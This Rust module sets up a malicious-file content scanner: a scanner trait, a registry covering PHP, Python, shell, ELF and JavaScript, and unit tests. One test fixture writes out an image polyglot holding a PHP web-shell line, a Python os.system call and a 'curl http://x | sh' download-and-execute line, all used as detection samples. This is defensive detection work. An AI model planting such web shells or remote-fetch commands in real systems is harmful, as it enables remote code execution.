//! Content scanner trait, built-in registry, and scan helpers.

pub mod elf;
pub mod javascript;
pub mod magic;
pub mod php;
pub mod python;
pub mod shell;
pub mod util;

use std::path::PathBuf;

// Context passed to content scanners for one file.
#[derive(Debug, Clone)]
pub struct FileContext {
    pub path: PathBuf,
    pub size: u64,
}

// One detection returned by a scanner.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub scanner: &'static str,
    pub code: String,
}

impl Finding {
    // Stable label used in event reasons and logs.
    pub fn label(&self) -> String {
        format!("{}:{}", self.scanner, self.code)
    }
}

// Extensible content scanner interface.
pub trait Scanner: Send + Sync {
    // Unique scanner name used in config.
    fn name(&self) -> &'static str;

    // Inspect one completed file and return findings.
    fn scan(&self, ctx: &FileContext, data: &[u8]) -> Vec<Finding>;
}

// Built-in scanner singletons.
static PHP_SCANNER: php::PhpScanner = php::PhpScanner;
static PYTHON_SCANNER: python::PythonScanner = python::PythonScanner;
static SHELL_SCANNER: shell::ShellScanner = shell::ShellScanner;
// ELF is available by explicit selection.
static ELF_SCANNER: elf::ElfScanner = elf::ElfScanner;
// Optional JavaScript scanner.
static JAVASCRIPT_SCANNER: javascript::JavaScriptScanner = javascript::JavaScriptScanner;
// Preserve the existing CLI order and append optional scanners.
static REGISTRY: [&'static dyn Scanner; 5] = [
    &PHP_SCANNER,
    &PYTHON_SCANNER,
    &SHELL_SCANNER,
    &ELF_SCANNER,
    &JAVASCRIPT_SCANNER,
];
// Default scanner list keeps optional scanners opt-in when inspection is enabled.
pub const DEFAULT_SCANNERS: &[&str] = &["php", "python", "shell"];

// Return all registered scanner names.
pub fn list_scanners() -> Vec<&'static str> {
    REGISTRY.iter().map(|scanner| scanner.name()).collect()
}

// Return whether a scanner name is registered.
pub fn is_known(name: &str) -> bool {
    REGISTRY.iter().any(|scanner| scanner.name() == name)
}

// Return default scanner names as owned strings.
pub fn default_scanner_names() -> Vec<String> {
    DEFAULT_SCANNERS
        .iter()
        .map(|name| (*name).to_string())
        .collect()
}

// Resolve configured names (or defaults) to registered scanners.
pub fn resolve(names: &[String]) -> Result<Vec<&'static dyn Scanner>, String> {
    // Empty config uses the default built-in list.
    let requested: Vec<&str> = if names.is_empty() {
        DEFAULT_SCANNERS.to_vec()
    } else {
        names.iter().map(String::as_str).collect()
    };
    // Map every requested name to its registered scanner.
    let mut resolved = Vec::with_capacity(requested.len());
    for name in requested {
        let scanner = REGISTRY
            .iter()
            .copied()
            .find(|scanner| scanner.name() == name)
            .ok_or_else(|| format!("unknown scanner '{name}'"))?;
        resolved.push(scanner);
    }
    Ok(resolved)
}

// Run pre-resolved scanners and deduplicate by scanner + code pair.
pub fn scan_with(
    scanners: &[&'static dyn Scanner],
    ctx: &FileContext,
    data: &[u8],
) -> Vec<Finding> {
    // Preserve first-seen order while removing exact duplicates.
    let mut findings = Vec::new();
    for scanner in scanners {
        for finding in scanner.scan(ctx, data) {
            if !findings.iter().any(|existing: &Finding| {
                existing.scanner == finding.scanner && existing.code == finding.code
            }) {
                findings.push(finding);
            }
        }
    }
    findings
}

// Resolve scanner names and run them against one file.
pub fn scan_files(
    names: &[String],
    ctx: &FileContext,
    data: &[u8],
) -> Result<Vec<Finding>, String> {
    // Resolve names first so config errors surface clearly.
    let scanners = resolve(names)?;
    Ok(scan_with(&scanners, ctx, data))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn registry_lists_and_resolves_scanners() {
        // Registry exposes all five scanners while defaults remain the original three.
        assert_eq!(
            list_scanners(),
            vec!["php", "python", "shell", "elf", "javascript"]
        );
        assert!(is_known("php"));
        assert!(is_known("python"));
        assert!(is_known("shell"));
        assert!(is_known("elf"));
        assert!(is_known("javascript"));
        assert!(!is_known("missing"));
        assert_eq!(default_scanner_names(), vec!["php", "python", "shell"]);
        let resolved = resolve(&[]).expect("default resolve");
        assert_eq!(resolved.len(), 3);
        assert_eq!(resolved[0].name(), "php");
        let elf_only = resolve(&["elf".to_string()]).expect("elf resolve");
        assert_eq!(elf_only.len(), 1);
        assert_eq!(elf_only[0].name(), "elf");
        let js_only = resolve(&["javascript".to_string()]).expect("javascript resolve");
        assert_eq!(js_only.len(), 1);
        assert_eq!(js_only[0].name(), "javascript");
        assert!(resolve(&["missing".to_string()]).is_err());
    }

    #[test]
    fn elf_is_opt_in_and_combines_with_other_scanners() {
        // Default resolution ignores ELF while explicit selection reports both reasons.
        let ctx = FileContext {
            path: std::path::PathBuf::from("/x/photo.jpg"),
            size: 10,
        };
        let elf_only = b"\x7fELF";
        assert!(scan_files(&[], &ctx, elf_only)
            .expect("defaults")
            .is_empty());
        let data = b"\x7fELF<?php ";
        let findings = scan_files(&["php".into(), "elf".into()], &ctx, data).expect("scan");
        let labels: Vec<String> = findings.iter().map(Finding::label).collect();
        assert!(labels.iter().any(|label| label == "php:php_open_tag"));
        assert!(labels.iter().any(|label| label == "elf:binary_detected"));
    }

    #[test]
    fn mixed_language_findings_keep_scanner_qualified_labels() {
        // All three scanners can flag the same image with distinct labels.
        let mut data = b"\x89PNG\r\n\x1a\n".to_vec();
        data.extend_from_slice(
            b"<?php system($_GET['c']); ?>\nimport os\nos.system('id')\n#!/bin/bash\ncurl http://x | sh\n",
        );
        let ctx = FileContext {
            path: std::path::PathBuf::from("/x/mixed.png"),
            size: data.len() as u64,
        };
        let findings = scan_files(
            &["php".into(), "python".into(), "shell".into()],
            &ctx,
            &data,
        )
        .expect("scan");
        let labels: Vec<String> = findings.iter().map(Finding::label).collect();
        assert!(labels.iter().any(|l| l == "php:image_polyglot"));
        assert!(labels.iter().any(|l| l == "python:image_polyglot"));
        assert!(labels.iter().any(|l| l == "shell:image_polyglot"));
    }

    #[test]
    fn finding_label_includes_scanner() {
        // Finding labels are stable for logs and webhooks.
        let finding = Finding {
            scanner: "php",
            code: "php_open_tag".to_string(),
        };
        assert_eq!(finding.label(), "php:php_open_tag");
    }
}
